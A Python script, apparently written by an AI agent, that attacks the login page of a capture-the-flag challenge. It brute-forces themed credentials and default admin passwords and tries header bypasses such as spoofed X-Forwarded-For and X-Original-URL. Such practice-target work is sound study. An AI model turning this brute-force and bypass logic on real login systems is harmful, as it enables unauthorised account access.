#!/usr/bin/env python3
"""
Usurper Auth Bypass - Automated Credential Testing
Author: Hermes Agent
Status: In Progress - Flag not yet recovered
"""

import requests
import itertools

BASE_URL = "https://the-usurper-may-pass-6.vercel.app/"

# GoT-themed credential candidates
HOUSES = ["Stark", "Lannister", "Targaryen", "Baratheon", "Tyrell", "Martell", "Greyjoy", "Tully", "Arryn"]
CHARACTERS = ["Robert", "Cersei", "Jaime", "Tyrion", "Daenerys", "Jon", "Sansa", "Arya", "Bran", "Theon", "Jorah", "Varys", "Littlefinger"]
PHRASES = ["winter is coming", "fire and blood", "hear me roar", "ours is the fury", "growing strong", "unbowed unbent unbroken", "we do not sow", "family duty honor", "as high as honor"]
TITLES = ["king", "queen", "lord", "lady", "hand", "protector", "usurper", "prince", "princess", "khaleesi"]

ADMIN_CREDS = [
    ("admin", "admin"), ("admin", "password"), ("admin", "flag"), ("admin", ""),
    ("root", "root"), ("root", "toor"), ("administrator", "administrator"),
    ("administrator", "password"), ("admin", "admin123")
]

FLAG_CREDS = [
    ("heCTF{flag}", ""), ("heCTF{admin}", ""), ("heCTF{usurper}", ""),
    ("flag{admin}", ""), ("CTF{admin}", ""), ("heCTF{fire_and_blood}", ""),
    ("heCTF{winter_is_coming}", ""), ("heCTF{the_usurper}", "")
]

def test_credentials(username, password):
    """Test a single credential pair"""
    resp = requests.post(BASE_URL, 
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        data={"username": username, "password": password},
        timeout=10
    )
    
    # Extract whisper from alert div
    import re
    whisper_match = re.search(r'class="alert alert-[^"]*">([^<]+)', resp.text)
    whisper = whisper_match.group(1).strip() if whisper_match else "No whisper"
    
    # Check for success indicators
    success_indicators = ["success", "welcome", "granted", "flag", "heCTF", "CTF{", "pass"]
    is_success = any(ind in resp.text.lower() for ind in success_indicators)
    
    return {
        "username": username,
        "password": password,
        "whisper": whisper,
        "status_code": resp.status_code,
        "is_success": is_success,
        "x_vercel_id": resp.headers.get("X-Vercel-Id", "")
    }

def brute_force_got():
    """Test GoT-themed combinations"""
    print("[*] Testing GoT-themed credentials...")
    
    # House + phrase combinations
    for house in HOUSES:
        for phrase in PHRASES:
            result = test_credentials(house, phrase)
            if result["is_success"] or "flag" in result["whisper"].lower():
                print(f"[!] INTERESTING: {house} / {phrase} -> {result['whisper']}")
                return result
    
    # Character + phrase
    for char in CHARACTERS:
        for phrase in PHRASES:
            result = test_credentials(char, phrase)
            if result["is_success"] or "flag" in result["whisper"].lower():
                print(f"[!] INTERESTING: {char} / {phrase} -> {result['whisper']}")
                return result
    
    # Title + phrase
    for title in TITLES:
        for phrase in PHRASES:
            result = test_credentials(title, phrase)
            if result["is_success"] or "flag" in result["whisper"].lower():
                print(f"[!] INTERESTING: {title} / {phrase} -> {result['whisper']}")
                return result
    
    print("[*] GoT brute force complete - no flag found")
    return None

def test_admin_creds():
    """Test admin/default credentials"""
    print("[*] Testing admin/default credentials...")
    for user, pwd in ADMIN_CREDS:
        result = test_credentials(user, pwd)
        if result["is_success"] or "flag" in result["whisper"].lower():
            print(f"[!] SUCCESS: {user} / {pwd} -> {result['whisper']}")
            return result
    print("[*] Admin creds complete - no flag found")
    return None

def test_flag_creds():
    """Test flag-format credentials"""
    print("[*] Testing flag-format credentials...")
    for user, pwd in FLAG_CREDS:
        result = test_credentials(user, pwd)
        if result["is_success"] or "flag" in result["whisper"].lower():
            print(f"[!] SUCCESS: {user} / {pwd} -> {result['whisper']}")
            return result
    print("[*] Flag creds complete - no flag found")
    return None

def test_header_injection():
    """Test header-based bypasses"""
    print("[*] Testing header injection...")
    headers_to_try = [
        {"X-Forwarded-For": "127.0.0.1"},
        {"X-Original-URL": "/admin"},
        {"X-Rewrite-URL": "/admin"},
        {"User-Agent": "admin"},
        {"Referer": "https://the-usurper-may-pass-6.vercel.app/admin"},
        {"X-Custom-Header": "admin"},
    ]
    
    for headers in headers_to_try:
        h = {"Content-Type": "application/x-www-form-urlencoded"}
        h.update(headers)
        resp = requests.post(BASE_URL, headers=h, data={"username": "admin", "password": "admin"}, timeout=10)
        if "flag" in resp.text.lower() or "heCTF" in resp.text:
            print(f"[!] HEADER SUCCESS: {headers}")
            return resp.text
    print("[*] Header injection complete - no flag found")
    return None

def main():
    print("[*] Starting Usurper Auth Bypass testing...")
    
    # Test in priority order
    test_admin_creds()
    test_flag_creds()
    brute_force_got()
    test_header_injection()
    
    print("\n[*] All automated tests complete. Manual analysis needed.")

if __name__ == "__main__":
    main()